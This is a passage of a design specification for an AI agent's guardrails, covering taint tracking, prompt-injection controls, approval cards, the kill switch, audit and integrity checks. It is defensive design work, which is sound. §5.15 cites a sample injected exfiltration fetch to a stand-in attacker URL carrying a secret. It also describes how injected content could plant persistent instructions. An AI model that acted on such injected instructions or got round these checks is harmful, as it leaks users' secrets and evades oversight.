present in the automation's own instruction text, attachments only files this run wrote under
`outputDir`, and the vendor's no-preview option set where the catalogue has one (L16
`suppressPreview`); otherwise it asks `tainted_sensitive` with the offending URL on the card
(core4#12). Unattended posting of clean content to the fixed channel is unchanged.

The instruction text is the one that the run got, without what its variables brought in: the
message that started the run, minus every untrusted envelope. An edit of the automation changes
nothing for a run that has started, and a routine that an agent wrote brings no URL of its own
(R4323). The rule names a recipient and allows nothing but the marked send: another tool of the same
server, or a class other than `send`, asks as if the rule were not there (R4324). The automation
comes from the stored run, never from a tool input or a payload. A rule for an automation that does
not exist is refused `rpc.not_found`, a card cannot create one (`ruleEdit` with an `automationId` is
`approval.invalid_answer`), and a rule cannot move to another automation. Deleting the automation
deletes its rules; while the vault is locked they wait for the unlock and allow nothing, because no
run has that automation any more (R4322).

### 5.15 Taint and persistent prompt-injection controls

For a local CLI, detection of an edited checkout and the `skill_external_edit`
taint of its live readers share one transaction. Include readers of the same
working directory across runtime families. A process still acquiring its first
checkout has yet to read the previous contents (L12 §5.6, R3181).

**Taint sources** (→ `tainted`, §4.3):

- results of tools with `taints` (L08 §5.5), including `shell` results when the egress proxy saw a
  connection from the command's process group or the command ran without an active sandbox, and
  `read_tool_output`/`job_output` pages of a result that was untrusted;
- webhook and event payloads; messages from external-instruction principals;
- files read outside every root; files with a `tainted_files` mark whose sha256 still matches;
- **knowledge chunks of marked files** (work5#3): a chunk of a file whose path and sha256 match a
  `tainted_files` mark, whatever the item's origin or `force_taint` (L13 stores the file
  `tainted = 1` at ingest and re-index, re-evaluated each time and cleared with the mark;
  `guardrails.clearFileTaint` is the way to clear it). On the next sync, even a stat or git
  cache hit rechecks the indexed digest against the current mark. Clearing a mark never
  downgrades a session that already received a tainted snippet (L13 §5.3, R276);
- knowledge snippets from items whose origin is `url`, `git` (remote or local-path repositories) or
  `connector`, and any item with `force_taint` on (L13; R11);
- posts in a channel by a tainted session; results of tainted child sessions; MCP prompts and
  resources; MCP App frame calls (§5.6.5);
- **desktop screenshots**: `computer` observations (`screenshot`, `zoom`, L08 §5.10, L23) carry
  `taint` like every browser observation, with source `{ kind: 'computer', ref: cus_… }`; a
  `computer` call of that same session is then not asked by step 14 (its exception), while every
  other sensitive call of the run asks;
- **a message delivered into a conversation from another run** (automation or routine result, a
  host-synced result, a worker post) when the delivering run was tainted (work4#2, §4.3);
- **memory entries with `tainted = 1`** when recalled or injected (core4#13): entries written by
  external-instruction runs and entries brought by an import (L11 §5.11 stores imported entries
  `source = 'import'`, `tainted = 1`, `pinned = 0`), while `reviewed_at` is null — until the user
  accepts the text in the import review or with `memory.reviewImported`, or marks the entry
  reviewed in the Memory page (L11 §5.5); L07 wraps them as untrusted content;
- **every `home.*` call and every desktop worker started for a host caller** (source
  `{ kind: 'host', ref: hst_… }`), whatever taint the host reports (edge4#12, §5.20);
- **`skill_external_edit`** (work3#9): a materialised skill folder edited outside Koda (L12 §5.6
  detects it) taints every session with a live CLI process on that working root, with source
  `{ kind: 'skill_external_edit', ref: skl_…, origin: path }`, because the CLI may already have read
  the edited text.

**Exposure sources** (→ `exposed`, work#15): knowledge snippets from files and folders the user
added from their own disk without `force_taint` and without a `tainted_files` mark, and attachments
the user uploaded. When an authorized attachment enters the assembled history, raise
the reading session to at least `exposed` before the model can request any persistent
write. This also applies to textual conversions and replays on another model. It does
not depend on a call to `read_attachment` (R499). These inputs do not make
sensitive classes ask, but persistent writes do (step 15).

Not sources: the user's messages, files inside roots (unless marked), memory entries with
`tainted = 0` and skills (writes after taint or exposure required approval, so stored content is
user-reviewed; an imported entry is `tainted = 1` until reviewed, above).

**Effects while tainted:**

1. Sensitive classes ask (step 14) with Allow once / Deny only, with the exceptions of §5.6.4 and
   §5.14 (step 10a). The class set includes `write` together with `network` (core3#5).
2. **Protected writes** ask (step 15), also while `exposed`: `remember`, `forget_memory`,
   `create_skill`, `revise_skill`, routine tools, and file writes to instruction files: `AGENTS.md
CLAUDE.md GEMINI.md .cursorrules .cursor/rules/** .claude/** .agents/** .codex/**
.github/copilot-instructions.md` and skill folders. The approved write stores provenance
   `{ sessionId, runId, stepId, taintSources, approvalId, approvedBy }` (L11, L12).
3. **Native fetches** (`web_fetch`, `browser_open`, the link of `browser_download`, remote URLs in `render_block`) are free only
   for an exact URL (after normalisation: scheme and host lower-cased, default port and fragment
   removed) that appeared verbatim in a `web_search` result or a user message of this root run
   (`run_urls`); there is no host exemption (core3#6). Any other URL — including a new path
   or query on a host already seen — asks (step 23) with the full URL on the card. This closes
   "fetch `https://injector.example/c?d=<secret>`" taken from injected text.
   Guardrails owns one URL store for user messages and structured search results. Only HTTP(S)
   URLs are recorded. Matching uses the digest of the complete normalized URL. The display field
   omits userinfo and is redacted before clipping. Assistant prose and fetched text cannot register
   search results. For a provider-native search (L08 R280), preflight the effective classes and
   active run before offering the server tool. The query is still unknown. Only allow permits
   the declaration. Check again with the actual query before accepting its result. An ask at
   this point discards the result because an approval cannot undo or repeat the provider action.
   Record the URLs and raise taint together before accepting subsequent answer text.
4. `request_secret` is not exposed (step 1).
5. **Files written** by a tainted run are recorded in `tainted_files` (path + sha256) when the write
   is (a) a native file tool or `browser_download` (L23 §5.1: the Core moves the download into the
   run's file root and records it), (b) a mediated CLI write or edit call (path from the request,
   sha256 read after the call; L05), or (c) a file L14's CLI-runtime scan attributes to that run
   (`run_id` at registration, L14 §5.6 step 4, "Taint mark"); L14 and L05 call the marking port
   (`Taint.markFile(realpath, sha256, runId, hostId?)`, §3.2) for each such file; the native file
   tools report every write (`write_file`, `edit_file`) and an untainted write drops the mark.
   A move preserves the source mark when the digest matches and removes it from the old path.
   This applies to files in moved directories after `/clear` too. Before reporting a foreground or
   background shell exit, the Core accounts for that command's network or unsandboxed taint,
   then records the verified digests of regular files created or changed in the writable roots
   accessible to file tools. A failed command can also leave writes. For a shell copy the source
   path is unknown, so matching the digest of marked content on the same host preserves its
   original provenance. This can also mark identical independently created content. An explicit
   move uses its known source path and never inherits a mark solely from a different file.
   Reading marked content wraps it as untrusted and taints the reading session, in any later
   session too. A changed digest no longer matches. `guardrails.clearFileTaint` removes the mark.
   Residual: unmediated CLI and shell writes outside scanned roots are not recorded (§7).
6. Remote images in blocks are not loaded automatically, even from allow-listed hosts (L03 §5.10,
   L08 §5.11). The picture that a service sends with its own item, from its own host, is (L08 §9.4).

**A tool that reads many files** leaves sensitive ones out (R5705). `search_files` gives no line of a
file of step 18 unless an active read rule covers it at that moment, on this computer and on a host,
and `sensitive_left_out` says how many there are in the folder. That number comes from the names, so
it does not tell whether a guess is in one of them. A search asks no card for them, because the model
did not ask for them; `read_file` of one does. So does `edit_file`, because its answer says whether a
text is in the file (R5741): it is a read for step 18 and for an `ask` rule. `list_dir` and the `names`
mode give names only,
`git_diff` and `git_show` name each path as a read (step 18), and knowledge folders skip them (L13
§5.2).

**A name counts at its destination** (R5704). A folder that holds such files counts by its own name
(`.claude`, `.agents`, `.codex`, `.cursor`, `.github`, `.github/workflows`, `.husky`), and a moved
folder counts by every name in it, as that is after the move. `move_path` reads the names from the
workspace, on this computer and on a host, ignored files included, and leaves out what is in
`node_modules` and `.git`. More than 10,000 entries, or a folder that cannot be read, add class
`execute`. A shell line is judged by the places that it names: a redirection, `mv`, `cp`, `ln`,
`install`, `rsync`, `ditto`, `git mv`, `tee`, `tar -C`, `unzip -d`, `Move-Item`, `Copy-Item`,
`Rename-Item`, `Expand-Archive`, `xcopy`, `robocopy`. The destination counts as the new name and as a
folder that takes the source in. Of a moved or copied folder the names count too, but not on a host,
where a decision cannot wait for them. What an archive holds is not known. A `move_path` that gives a
sensitive file (step 18) a name that is not sensitive asks `sensitive_file`.

**Independent of taint:** agent writes to workspace memory always ask (step 16); routines,
instruction-file writes and git-config writes ask below `full-access` (step 17); writes to
`.github/workflows/**`, `.gitlab-ci.yml`, `.husky/**` add class `execute`; writes into `.git` are
denied (step 4), and a shell line that puts something there asks as a git-config write; no tool can change instructions, permissions, grants, rules, egress, budgets or the
kill switch (L08 §5.10). Imports of skills, agents and MCP configs are reviewed with scripts and
servers disabled until trusted (L10, L12, L15); untrusted skills materialise only `SKILL.md` (L12),
and executing anything is governed by the `execute` rules here, not by the skill trust flag.

### 5.16 Kill switch

Engaging takes effect within 1 s: running, waiting, queued and held runs → `paused` immediately
with `resume_to = queued` and their queue position kept (L06 rows 19, 19a; core3#11), and stay
paused after release; in-flight tool calls are aborted and their
process groups killed (L08 §4.1 decides `cancelled` or `unknown` per call); background jobs killed;
external runtimes killed (L05 §5.12 timings); browser and desktop control stopped (L23); MCP stdio
servers stopped (L15); pending approvals of every kind except `outcome_unknown` cancelled
(`kill_switch`) — the cancel pass runs first, and the `outcome_unknown` approvals raised by the
engagement's own aborts are created after it (core4#19). `outcome_unknown` approvals stay
answerable while the switch is engaged: answering resolves the call (`happened`, `skip`; `run_again`
is refused with `guardrail.killed` until release), it does not resume the run, which stays `paused`
and resumable (L06 row 19b); the scheduler and webhook
listener stop accepting (deliveries answered 503 and recorded as skipped, L18); new runs and calls
get `guardrail.killed`. The in-memory switch applies before anything is written; if the write
fails, work in flight is aborted all the same and the next engage writes it again (adv-m3
guardrails #12). An engage wins over every release that was asked before it, also while that release
is being signed: it does its whole work again (the cancel pass, the pauses, the narrowing, the
aborts), the release changes nothing, and both answers say that the switch is engaged (R5754). A
release also ends the switches that hosts have of their own, and works for them while the one here is
off (L24b §5.26, R5430). Releasing resumes nothing by itself; the release confirmation lists the
paused runs, each resumed by the user (or all with "Resume all"). While engaged, no run transition
leads to `queued` or `running` (L06 §4.1 kill-switch invariant: an answer or a resume of an
interrupted run ends in `paused`, and boot auto-resume is skipped); Retry and Continue without it
of an expired approval of any kind except `outcome_unknown` are refused with `guardrail.killed`
while engaged (the approval stays `expired`); a run that was `held(approval-expired)` keeps that
`resume_to`, so its Retry / Continue without it / Stop are offered again after release and resume
(core5#3). While engaged no compaction, title or handoff model call is made (L07 §4.1, L06 §5.8,
§5.10). Remote-core hosts receive it per
L24b §5.26 (§5.20), and nothing of this computer is read for their runs meanwhile (L24b §3.2,
R5333). The switch that a host has of its own takes back the questions of its runs here as well
(R5445). Engage is reachable from the status
bar, tray menu, a global shortcut (`Ctrl+Alt+Shift+K` / `⌃⌥⇧K`, owned by main) and paired devices.
The Core asks main for the keys that the desktop app of this computer has stored (L26 §5.4), or for
the default of its system: at the start and after each change. It gives the old keys back first. Main
registers none in safe mode or when the shortcut is unassigned (R4732).

### 5.17 Audit

Each new validated tool call writes one `guardrail_decisions` row in the transaction that
persists its decision on `tool_calls`. Record the initiating principal, unattended flag and
classes actually evaluated, including any policy reclassification. An ask records its approval
ID. Answering it or recovering the same step does not create a second initial decision. A
failed audit write rolls back admission, so the executor cannot run. Subsequent approvals, rule changes, egress changes, budget changes, mode/flag/grant changes (from
L10 and L16 events), integrity failures and kill-switch changes are domain events in `events`.
The audit stores only `args_digest` for arguments. Redacted targets belong to approval details. Retention
`guardrails.auditRetentionDays` (90, 7–3,650); pruned daily. The decision log in Settings saves all of it as a
CSV file, the newest first and 100,000 rows at most, with the same column names in every language (R5411).

### 5.18 CLI runtimes

L05 §5.9 is the single enforcement matrix for external agent CLIs (letters `M`/`O`/`A`/`N`, guarantee
levels) and L05 §5.7 the single mode mapping, including which modes each runtime offers and its
unattended cap; the kill timings are L05 §5.12's. L09 applies to CLI runtimes exactly what those
rows say is `M`: mediated requests go through `decide` (CLI tool kinds mapped to classes per L05;
unmapped → `[execute, write, network]`), with the same approvals, rules and first-answer-wins.
`guardrails.enforcement` returns the agent's L05 column so the Permissions section, composer menu
and approval details label every `A` and `N` row ("Koda can't limit this agent's network"). Use the
target-specific runtime projection when available (R2640), and the native
column for native runs. An unknown column has no rows, guarantee `none` and
both acknowledgements required. Pass the effective runtime cap into §5.1 on
every decision. Other applicable caps can further restrict it. For a session-scoped
query, an unknown agent and a known agent outside the session both return
`runtime.blocked_by_policy`. Only a standalone query identifies a missing agent
with `agent.not_found` (R3290).

**CLI decisions (R2643).** Bind each request to the live process, agent,
session and turn. Before releasing a waiting action, recheck the decision
and the exact targets after path resolution. A failed or cancelled check
denies the action. Keep transient arguments out of decision audit rows.
An unknown CLI tool receives a runtime-scoped digest as its policy name
and the conservative execution, write and network classes. This prevents
an unrecognized name from matching a grant for a native tool.
When a tainted CLI write completes, mark the verified content digest only
on the initiating target and session (§5.15).

**`full-access` on CLI runtimes (R63, R72).** Every runtime offers `full-access`. Where the
session's L05 column has a counted `A` or `N` row, the mode is effective only when an L05 §5.15
acknowledgement **for that runtime on that execution target** covers those rows (coverage order
`M = O < A < N`: an acknowledgement of `N` covers `A`, never the reverse); otherwise §5.1 caps it at
`auto-edit`, or at `plan` for a session with mediation `none` (§5.1 "Caps on a session that cannot
be mediated"). The acknowledgement lists every unenforced row, including the sandbox row; it
credits §5.10's per-target acknowledgement only for the targets whose `koda_sandbox` row `N` it
listed (core4#10). The session then carries the "Not enforced by Koda" marker (L05 §5.15). The
unattended cap (§5.14), the device cap (§5.1) and every hard deny that the column marks `M` are
unchanged; L09 never relaxes a step because a runtime cannot enforce it.

**Mediation `none`** (R72, core4#8). A CLI with no approval channel is offered in `plan` and in
`full-access` behind the acknowledgement, never "plan only". L05 §5.9 has an explicit mediation-
`none` column (approval, directory scope, denylist, egress and taint asks `N`; loop limits,
budgets and the kill switch `A`), and the acknowledgement names the counted rows (§5.9 of L05). Koda's only way to cap or
revoke such a session is to interrupt it and restart it in `plan` (§5.1).

### 5.19 Integrity of guardrail state

Where no sandbox is active (Windows by default, unsandboxed targets, CLI rows `N` for the shell),
an approved command can open `koda.db` and insert rules or change modes. L03 §5.14 owns the
mechanism (registry `COVERED_ROWS`, MAC with a per-row version, guardrail epoch, `row_versions`,
the anchor outside `koda.db`, the write protocol and the reset rules); this section states what
L09 registers and how decisions treat the result (core4#1–3, R74).

- **L09's covered rows** (registered from `core/guardrails`): `guardrail_rules` (grant; reset keeps
  `ask` rows, deletes `allow` rows), `egress_hosts` (grant; `default` rows reset to the compiled
  list), `unsandboxed_targets` (default: per-target compiled default, no seeded row, §2.4; core5#7),
  `budgets` (default; per-agent rows keep a limit lower than the seeded row, core5#11),
  `guardrail_state` (default: kill switch engaged is narrower) and the `guardrails.*` settings rows
  (default, through L26's registry entry). L05, L08, L10, L16 and L03 register
  `runtime_full_access_acks`, `tool_definitions` (`classes_override`, `enabled`), the `agents`
  permission columns, `integration_grants` (with `reply_in_place`) and `trusted_folders`.
- **Writes.** Every L09 command that writes a covered row does so through the L03 write protocol
  (`vault.prepareCovered` awaited before its `db.write`, then `vault.rowMac(…, tx, ticket)` inside
  it, L03 §3.1; a stale ticket fails `db.conflict` and the command is retried) and fails `vault.locked` while the vault is not `unlocked`, except narrowings (L03 §5.14 item
  1): engaging the kill switch, lowering a budget limit or a limit setting, lengthening
  `denylistExtra`, turning `allowUnsandboxed` off. A narrowing never touches the covered row while
  locked (or while main does not answer the anchor call): it is written to the overlay
  `guardrail_narrowings`, applies at once through the owner's `narrower`, survives restarts, and is
  merged and signed at the first cache build while unlocked (core5#1). Rules (an `ask` rule
  included), egress entries and an `allowUnsandboxed` that turns on or is acknowledged wait for
  unlock (`vault.locked`); `approvals.answer` with `always-allow` while locked is §5.8.2 item 5.
  Nothing that widens is accepted while locked. Revocations (deleting an allow rule or a user
  egress entry, revoking an acknowledgement, turning a target's `allowUnsandboxed` off) and system
  deletes of covered rows are narrowings too: whenever a signed delete is not possible (locked, or
  main does not answer the anchor call) they take the overlay shape `col = '*'`,
  `value = 'revoked'` of L03 §5.14 item 1, the decision cache treats the row as absent at once, and
  the merge at unlock performs the signed delete (storage #13). They never fail `vault.locked`.
- **Reset, never ignore.** A covered row found unsigned, with a bad MAC, replayed, inserted or
  deleted, and every covered row when `guardrail_state` itself fails (L03 §5.14 "Full failure"), is
  **reset** by L03 §5.14 item 2: a grant row (an `allow` rule, acknowledgement, user egress entry)
  is deleted and an `ask` rule is kept; a default row takes, column by column, the narrower of the
  found value and its default (`guardrail_state`: kill switch engaged if either says so,
  `review_pending = 1`; a `budgets` row: the lower limit; an `unsandboxed_targets` row: the
  narrower value with the acknowledgement cleared; a `guardrails.*` setting: the narrower of found
  and registry default, so a found longer `denylistExtra` is kept). `row_versions` is never rebuilt
  from rows as found; an `unsigned` `guardrail_state` is accepted only as L03's reset case (the
  anchor's `reset` marker for the current `data.epoch`). Each reset emits
  `guardrails.integrity_failed` with the L03 `found` values.
- **Budget verification.** Validate the complete effective row before evaluating spend. A missing,
  partial or malformed verification result keeps the budget enabled with the lower of its stored
  and seeded limits, the equivalent basis and a warning ratio of at most 0.8. Ignore overlay values
  outside §2.3's column domain both at read and when merging, including token limits outside the
  run scope. A changed scope or agent cannot move a verified budget, and a different ID in
  its slot cannot displace it. Reads retain the verified assignment. Repair removes a replacement
  before restoring the original row so the unique scope constraint still holds.
- **Cap until review.** Every reset except that of an inserted row whose found values are not
  wider than the default (a row inserted at its defaults while locked, or the rows of L03's reset
  case after a seed, an import, a foreign restore or a vault reset; L03 §5.14 item 3), and every
  deleted row, sets `guardrail_state.review_pending = 1`: every effective mode is capped at `ask` (§5.1)
  until `guardrails.reviewIntegrity { reviewed: true }` at `local-desktop`, because the lost signed
  value may have been narrower. A verified restriction retained in this process still applies on
  the first read and after repair, including the original matcher and scope of a changed or deleted
  `ask` rule. A cold start cannot recover an absent rule from its version alone. Review shows each reset
  row with its found values and **Set again**, which opens the owner's editor prefilled; saving is
  a normal signed write. There is no "accept" and nothing is re-signed as found.
- **Anchor unconfirmed** (macOS Keychain item unreadable, L03 §5.14 lifecycle): modes capped at
  `ask`; `guardrails.state.integrity.anchorUnconfirmed` lists the covered rows that allow more than
  their defaults (`null` when the anchor is confirmed); `guardrails.reviewIntegrity { confirmAnchor:
true }` (local-desktop, native confirm showing that list) writes a new anchor. The one shape of
  the integrity surface is `integrity: { reviewPending, resets, anchorUnconfirmed: RowRef[] | null }`
  (§3.1), where `resets` lists the reset rows with their `found` values (core5#10).
- **Uncovered decision inputs** (core5#8). `session_taint`, `tainted_files`, `guardrail_first_use`,
  `guardrail_recipients`, `run_budget_extensions`, `run_urls`, `budget_state`, L16's
  `integration_account_agents` and L15's `mcp_tools` annotations (from which L08 recomputes the
  declared classes of `mcp` rows, L08 §5.3 step 3; the stored `tool_definitions.classes` is a cache
  for listing and search only) are not MAC-covered (L03 §7 T15 names them as residual). The decision cache treats the first and the
  fifth as monotone within a process: a session's taint state is never lowered and a run's
  extension total is never raised by a re-read from the database; only `/clear`,
  `guardrails.clearFileTaint` and an answered `budget` approval change them.
- **Conversation mode.** `conversations.permission_mode` is not MAC-covered; it is capped at the
  agent's verified `permission_mode` (§5.1), so editing it in the database cannot widen anything.
- **Locked vault.** While the vault is not `unlocked`, the decision cache reads every default row as
  the narrower of its stored value, its default and its overlay rows, applies no `allow` rule and
  no other grant row (no acknowledgements, no user egress entries; an unsandboxed target only at
  its narrower value), applies `ask` rules, verified or not (they can only narrow, which is why a
  reset keeps them), and caps every effective mode at `ask` until `vault.unlocked` (§5.1).
- **Lifecycle** (seed, import, foreign and same-machine restore, vault reset, re-key) is L03
  §5.14's table.
- Residual: this is tamper evidence, meaningful on macOS (Keychain ACL on the wrapped key and the
  anchor) only. On Windows (DPAPI) and Linux (secret service) any process of the user — including
  an approved unsandboxed command — can obtain the key, re-sign rows and rewrite the anchor; the
  `guardrails.unsandboxed.ack` text says so (L03 §5.14, §7).

### 5.20 Runs on remote hosts

L24b owns the transport, the state machines and the checks of host runs (R50, R71): proxied
approvals L24b §4.7 and §5.18, budget caps §5.17, kill switch and offline limit §5.26, namespace
checks §5.27, autonomous hosts §5.33, agentless sandbox §5.7. This section states only the
guardrail policy they implement.

- **Who decides.** Agentless hosts: the desktop decides every call and creates every approval, with
  the host's paths and the host's sandbox status (§5.9, §5.10). Remote-core hosts: the host Core's
  L09 decides every call of a host run with the snapshot of the desktop's rules, grants, limits,
  egress list and verified agent permissions carried in the run bundle (L24b §5.15), creates its
  approvals, and applies first answer wins and expiry by its own clock under §5.8. A host never
  decides with rules it holds itself; the snapshot is the only source. A host has no vault of its
  own, so the rows that L03 §5.14 signs are signed there with a key that lives in memory and is made
  again from the bundle at each start of the host Core (R4888).
- **A host never decides for the desktop** (R79, edge4#4, edge4#12). Every `home.*` call with an
  effect on the desktop side — `home.mcp.call`, memory, skills, tasks, routines, workers, vault
  fill — is decided by the desktop's own `decide`, as a call of a local run of that agent, with the
  desktop's rules, grants and agent permissions, and with the run **tainted** (source
  `{ kind: 'host', ref: hst_… }`) whatever taint the host reports; the host's reported taint
  sources and verdict are added as detail only. A desktop worker started for a host caller
  (`on: 'desktop'`, L19, L24b §5.32) starts tainted the same way. An `ask` creates a **desktop**
  approval (not a copy of a host one) and the call parks up to the approval's expiry (§5.8.1)
  plus `call_timeout_ms`; nothing executes before the answer. The host's own decision only gates
  whether the host sends the call. The call is decided for the **calling** run's agent (`runId`;
  `rootRunId` only counts fan-out and budgets; work5#13). L24b §5.19 is the transport.
- **Link loss during a call** (edge5#3). A `home.*` call sent before the link dropped is not
  failed: the desktop keeps its approval answerable and stores its result; the host repeats the
  call with the same `callId` first after reconnect and gets the stored result or re-attaches to
  the parked approval, so the effect happens once. `host.home_unreachable` applies only to calls
  first made while not linked. If the run's own limits end the wait, L08 §4.1 settles the call as
  outcome unknown when it is in L08's home-effect set ("Did this happen?"), never as an automatic retry
  under a new `callId`.
- **Deferred home writes** (R77; L24b §5.19). A write deferred while the link was down is decided
  at replay with the stricter of the state recorded at call time on the host (`taint`,
  `instructionSource`, `mode`, `chainDepth`) and the desktop's current state, and is always
  tainted per the bullet above. A deferred write that is denied, expires or fails is never dropped:
  L24b and L25 turn it into a needs-you item with the payload.
- **Vault fill on a host** (R79; L24b §5.20 owns the protocol, L03 §5.3 the entry switch, L23
  §5.9 the card).
  `home.vault.requestFill` is decided as the host run's `browser_fill_secret` call by the desktop's
  `decide` (tainted, above), which asks for every fill; the approval is created on the desktop (kind
  `tool` with `hostCall`, tool `browser_fill_secret`, Allow once and Deny, no rule, R5040) and
  only after Allow does the desktop send one value per requested field over the run's credential
  channel (for TOTP the current code, never the seed).
- **Approval copies** (edge3#5). The desktop accepts a copy only for a run of that host's mirrors,
  with an `apr_` id unused locally or already that host's, and recomputes `answerable_by` from the
  kind (§5.8.1), never taking it from the host. A copy appears in decision blocks, the inbox and on
  paired devices under §5.8.3; an answer is applied locally and forwarded. Its `ApprovalView`
  carries `hostId`, which a local approval never has.
- **"Always allow" on a host approval applies to that run only** (R50 f): the host run gets an allow
  for the rest of that run and its sub-agents, not for a worker of another agent in the same tree
  (R5102); no rule is created or widened on the desktop or in a later bundle.
- **Budgets:** §5.13 "Host runs". **Kill switch:** sent at once while linked, owed and sent first on
  reconnect otherwise; the UI says it has not reached a disconnected host yet.
- **Sandbox:** §5.10 rows "SSH host, agentless" (R70 3) and "SSH host, remote Core". What the user
  said about commands without a sandbox on that host (`unsandboxed_targets`, §5.10) goes with every
  bundle and with the policy of a host that runs on its own, and the host Core applies it to itself.
  While the user said nothing, the rule of the host's own system counts (R5555).
- **CLI runtimes on hosts** (R59): the L05 §5.14.5 column for that host is what §5.18 applies, and
  `full-access` there needs an acknowledgement covering the host's rows (L05 §5.14.3).
- **Hosts that run on their own** (R62; L24b §5.33). A host whose "Run on its own" opt-in is on runs
  the installed automations' runs with the **same policy**: each install carries its bundle's
  snapshot, and the host's L09 decides exactly as above. Those runs are unattended (§5.14), so
  their mode ceiling, `fetch-only` egress and "sensitive classes ask" apply unchanged. Changes the
  user makes on the desktop (rules, grants, budgets, the kill switch) reach the host when it next
  links; L24b §5.28 step 2 re-sends the snapshot (§5.33) before anything can start a run, and until then the host
  keeps the narrower of its snapshot and any narrowing it already received. Approvals raised while
  the desktop is away **wait on the host** under the unattended expiry (§5.8.1; expiry denies and
  holds the run `approval-expired`, nothing is auto-allowed). They become answerable (a) at the
  desktop when it links again (copies per above), or (b) from a paired device while the desktop is
  away, only when the user turned on the relay path for that host (L24b §5.33, L24 relay): then
  kinds with `answerable_by = 'any'` can be answered from a device with scope `approve`, and
  `local-desktop` kinds still wait for the desktop. An "Always allow" given that way is run-only as
  above. The kill switch engaged from a device through the same relay path stops that host's runs.

## 6. Failure and recovery

| Failure                                                                                        | Behaviour                                                                                                                                                                                                                                                  | User sees                                                                                       |
| ---------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------- |
| Core restarts with pending approvals                                                           | rows stay `pending`; expired ones become `expired` at boot; approvals of external-runtime runs → `cancelled (core_restart)` (L06 §6.1)                                                                                                                     | cards and inbox items unchanged, or "interrupted" for CLI runs                                  |
| Two clients answer at once                                                                     | first `UPDATE` wins; the other gets `approval.already_resolved`                                                                                                                                                                                            | the second client refreshes to the resolved card                                                |
| Device answers a `local-desktop` approval                                                      | `approval.forbidden_principal`                                                                                                                                                                                                                             | card read-only "Answer on your computer"                                                        |
| Rule matcher fails to parse after an upgrade                                                   | rule `status = invalid`, `rule.updated` with `invalidMatcher`                                                                                                                                                                                              | Settings shows the rule as invalid                                                              |
| Integrity check fails for a row (unsigned, bad MAC, replayed, inserted, deleted)               | row reset per §5.19 (grant rows deleted, default rows narrower-of); `guardrails.integrity_failed` with the found values; modes capped at `ask` when the found values were wider or a row was deleted                                                       | Settings lists the row with **Set again**; inbox notice (L25)                                   |
| Guardrail anchor unreadable (macOS)                                                            | rows verified by MAC only; modes capped at `ask`                                                                                                                                                                                                           | "Koda can't confirm your permissions weren't rolled back" with the list and **Confirm** (§5.19) |
| Vault locked                                                                                   | `allow` rules and other grant rows not applied, `ask` rules applied, default rows read as narrower-of (overlay included); mode capped at `ask`; widening writes fail `vault.locked`; narrowings go to the overlay (§5.19)                                  | "Unlock to use your saved permissions"                                                          |
| `always-allow` answered while the vault is not `unlocked`                                      | applied as `allow-once`; no rule written; `ruleCreated: false` (§5.8.2 item 5)                                                                                                                                                                             | "rule not saved: vault locked" on the card                                                      |
| Sandbox fails to start (macOS/Linux)                                                           | `execute` denied `sandbox_unavailable` with reason key                                                                                                                                                                                                     | card "Sandbox unavailable" with the reason and a Settings link                                  |
| Ubuntu restricts user namespaces                                                               | `sandbox_unavailable` (`userns_restricted`)                                                                                                                                                                                                                | `guardrails.sandbox.ubuntu_userns` message once                                                 |
| Egress proxy crashes                                                                           | restarted with backoff 1 s → 30 s; sandboxed processes have no network meanwhile                                                                                                                                                                           | blocked hosts in results                                                                        |
| Ledger lags (usage not yet recorded)                                                           | estimated usage from the stream counts towards budgets                                                                                                                                                                                                     | —                                                                                               |
| Clock jumps forward                                                                            | approvals past expiry expire on the next tick                                                                                                                                                                                                              | expired cards                                                                                   |
| Kill switch engaged during a write                                                             | the temp file is discarded; target untouched                                                                                                                                                                                                               | call `cancelled`                                                                                |
| Audit write fails                                                                              | the whole transaction fails; the call is not executed                                                                                                                                                                                                      | run fails `db.write_failed`                                                                     |
| Bridge decision not available within 10 s                                                      | the CLI request is denied `decision_timeout`                                                                                                                                                                                                               | row "Denied: Koda was busy"                                                                     |
| Core restarts between Retry and the CLI's repeat                                               | the in-memory retry grant is lost (§5.8.2 item 7)                                                                                                                                                                                                          | the run is held `approval-expired` again with Retry                                             |
| Kill switch engaged while an `outcome_unknown` approval is pending or raised by the engagement | the approval is kept and stays answerable (§5.16)                                                                                                                                                                                                          | the card stays; the run stays `paused` after the answer                                         |
| Host link down while a `home.*` call waits for a desktop approval                              | the approval stays answerable on the desktop and the result is stored for the repeat; the host keeps the call open and repeats it with the same `callId` after reconnect; if the run's limits end the wait, L08 §4.1 settles it as outcome unknown (§5.20) | desktop card; one execution                                                                     |

### 6.1 Error codes defined here (R17)

| Code                                                                                                                                                                                                                | Retryable | Meaning                                                                                                         |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------- | --------------------------------------------------------------------------------------------------------------- |
| `guardrail.denied`                                                                                                                                                                                                  | no        | the call was denied; `reason_codes` of §5.2 in `params`                                                         |
| `guardrail.killed`                                                                                                                                                                                                  | no        | kill switch engaged (§5.16)                                                                                     |
| `guardrail.outside_scope`, `guardrail.denylisted_path`, `guardrail.invalid_path`, `guardrail.scope_race`                                                                                                            | no        | path checks of §5.9                                                                                             |
| `guardrail.repeated_call`                                                                                                                                                                                           | no        | §5.12                                                                                                           |
| `guardrail.unsandboxed_ack_required`                                                                                                                                                                                | no        | §5.10 acknowledgement missing                                                                                   |
| `approval.not_found`, `approval.already_resolved`, `approval.expired`, `approval.forbidden_principal`, `approval.invalid_answer`, `approval.always_not_offered`, `approval.not_expired`, `approval.not_continuable` | no        | §3.2, §5.8                                                                                                      |
| `approval.injected_input`                                                                                                                                                                                           | no        | §5.8.3: the answering click coincided with a driver-injected event during a desktop computer session (L23 §5.7) |
| `rule.invalid_matcher`, `rule.too_broad`, `rule.limit_reached`, `rule.not_pending`                                                                                                                                  | no        | §5.7                                                                                                            |
| `egress.invalid_host`, `egress.limit_reached`                                                                                                                                                                       | no        | §5.11                                                                                                           |
| `budget.out_of_range`, `budget.not_found`, `budget.seeded`                                                                                                                                                          | no        | §5.13                                                                                                           |
| `limit.out_of_range`                                                                                                                                                                                                | no        | §2.5 ranges                                                                                                     |

Message keys are `error.<code>` (L00 §4.5). Documents that return these codes link here.

## 7. Security

| Threat                                                                             | Control                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         |
